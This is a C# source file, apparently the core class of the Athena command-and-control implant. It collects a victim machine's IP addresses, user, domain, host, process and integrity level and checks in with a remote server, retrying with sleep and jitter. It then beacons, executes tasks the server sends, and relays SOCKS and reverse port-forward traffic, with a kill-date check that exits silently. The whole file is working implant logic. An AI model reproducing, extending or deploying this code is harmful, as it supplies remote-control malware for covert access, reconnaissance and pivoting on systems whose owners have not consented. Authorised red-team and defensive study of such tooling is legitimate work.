using Agent.Interfaces;
using Agent.Models;
using Agent.Utilities;
using Autofac;
using System.Diagnostics;
using System.Net;
using System.Net.NetworkInformation;

namespace Agent
{
    public class AthenaCore : IAgent
    {
        private IAgentConfig config { get; set; }
        private IEnumerable<IProfile> profiles { get; set; }
        private IEnumerable<IAgentMod> mods { get; set; }   
        private ILogger logger { get; set; }
        private ITaskManager taskManager { get; set; }
        private ITokenManager tokenManager { get; set; }
        private IProfile? _profile;

        //Will need ISocksManager, IRpfwdManager, IForwarderManager
        public AthenaCore(IEnumerable<IProfile> profiles, ITaskManager taskManager, ILogger logger, IAgentConfig config, ITokenManager tokenManager, IEnumerable<IAgentMod> mods)
        {
            this.profiles = profiles ?? Enumerable.Empty<IProfile>();
            this.taskManager = taskManager;
            this.logger = logger;
            this.config = config;
            this.tokenManager = tokenManager;
            this.mods = mods ?? Enumerable.Empty<IAgentMod>();

            _profile = SelectProfile(99);
            if (_profile is not null)
            {
                _profile.SetTaskingReceived += OnTaskingReceived;
            }
        }
        public async Task Start()
        {
            try
            {
                if (!this.CheckKillDate())
                {
                    Environment.Exit(0);
                }

                if (this._profile is null)
                {
                    this.logger.Debug("No profile available to start.");
                    return;
                }

                await this.ApplyMods();

                const int maxCheckinRetries = 3;
                bool checkedIn = false;
                for (int attempt = 0; attempt < maxCheckinRetries && !checkedIn; attempt++)
                {
                    checkedIn = await this.CheckIn();
                    if (!checkedIn && attempt < maxCheckinRetries - 1)
                    {
                        await Task.Delay(Misc.GetSleep(this.config.sleep, this.config.jitter) * 1000);
                    }
                }

                if (!checkedIn)
                {
                    this.logger.Debug("CheckIn failed after retries.");
                    return;
                }

                await this._profile.StartBeacon();
            }
            catch (Exception e)
            {
                this.logger.Debug($"AthenaCore.Start error: {e.Message}");
            }
        }

        private async Task ApplyMods()
        {
            if (this.mods == null)
            {
                return;
            }


            foreach (var mod in mods)
            {
                try
                {
                    await mod.Go();
                }
                catch
                {

                }
            }
        }

        private IProfile? SelectProfile(int index)
        {
            var profileList = profiles.ToList();
            if (profileList.Count == 0)
            {
                return null;
            }

            if (index == 99 || index < 0 || index >= profileList.Count) //Default Value
            {
                return profileList[Random.Shared.Next(profileList.Count)];
            }

            return profileList[index];
        }

        /// <summary>
        /// Perform check-in with the server
        /// </summary>
        public async Task<bool> CheckIn()
        {
            if (_profile is null)
            {
                return false;
            }

            using var currentProcess = Process.GetCurrentProcess();
            string hostName = Environment.MachineName;
            try
            {
                hostName = Dns.GetHostName();
            }
            catch
            {
            }

            Checkin ct = new Checkin()
            {
                action = "checkin",
                ips = this.GetIPAddresses(),
                os = Environment.OSVersion.ToString(),
                user = Environment.UserName,
                host = hostName,
                pid = currentProcess.Id,
                uuid = this.config.uuid,
                architecture = Misc.GetArch(),
                domain = Environment.UserDomainName,
                integrity_level = tokenManager.getIntegrity(),
                process_name = currentProcess.ProcessName
            };

            try
            {
                CheckinResponse res = await _profile.Checkin(ct);

                if (res is null || res.status != "success")
                {
                    return false;
                }

                this.updateAgentInfo(res);

                return true;

            }
            catch
            {
                return false;
            }
        }

        /// <summary>
        /// Update the agent information on successful checkin
        /// </summary>
        /// <param name="res">CheckIn Response</param>
        private void updateAgentInfo(CheckinResponse res)
        {
            this.config.uuid = res.id;
        }

        private List<string> GetIPAddresses()
        {
            List<string> ipAddresses = new List<string>();
            try
            {
                var netInterface = NetworkInterface.GetAllNetworkInterfaces();

                foreach (var netInf in netInterface)
                {
                    foreach (var ipProp in netInf.GetIPProperties().UnicastAddresses)
                    {
                        ipAddresses.Add(ipProp.Address.ToString());
                    }
                }
            }
            catch (Exception e)
            {
                this.logger.Debug($"GetIPAddresses error: {e.Message}");
            }
            return ipAddresses;
        }

        private void OnTaskingReceived(object? sender, TaskingReceivedArgs args)
        {
            try
            {
                if (args?.tasking_response is null)
                {
                    return;
                }

                if (args.tasking_response.socks is { Count: > 0 })
                {
                    _ = this.taskManager.HandleProxyResponses("socks", args.tasking_response.socks);
                }

                if (args.tasking_response.rpfwd is { Count: > 0 })
                {
                    _ = this.taskManager.HandleProxyResponses("rportfwd", args.tasking_response.rpfwd);
                }

                if (args.tasking_response.tasks is not null)
                {
                    foreach (var task in args.tasking_response.tasks)
                    {
                        _ = this.taskManager.StartTaskAsync(new ServerJob(task));
                    }
                }

                if (args.tasking_response.delegates is not null)
                {
                    _ = this.taskManager.HandleDelegateResponses(args.tasking_response.delegates);
                }

                if (args.tasking_response.responses is not null)
                {
                    _ = this.taskManager.HandleServerResponses(args.tasking_response.responses);
                }

                if (args.tasking_response.interactive is not null)
                {
                    _ = this.taskManager.HandleInteractiveResponses(args.tasking_response.interactive);
                }
            }
            catch (Exception e)
            {
                this.logger.Debug($"OnTaskingReceived error: {e.Message}");
            }
        }
        //Is this correct?
        private bool CheckKillDate()
        {
            return this.config.killDate > DateTime.Now;
        }
    }
}
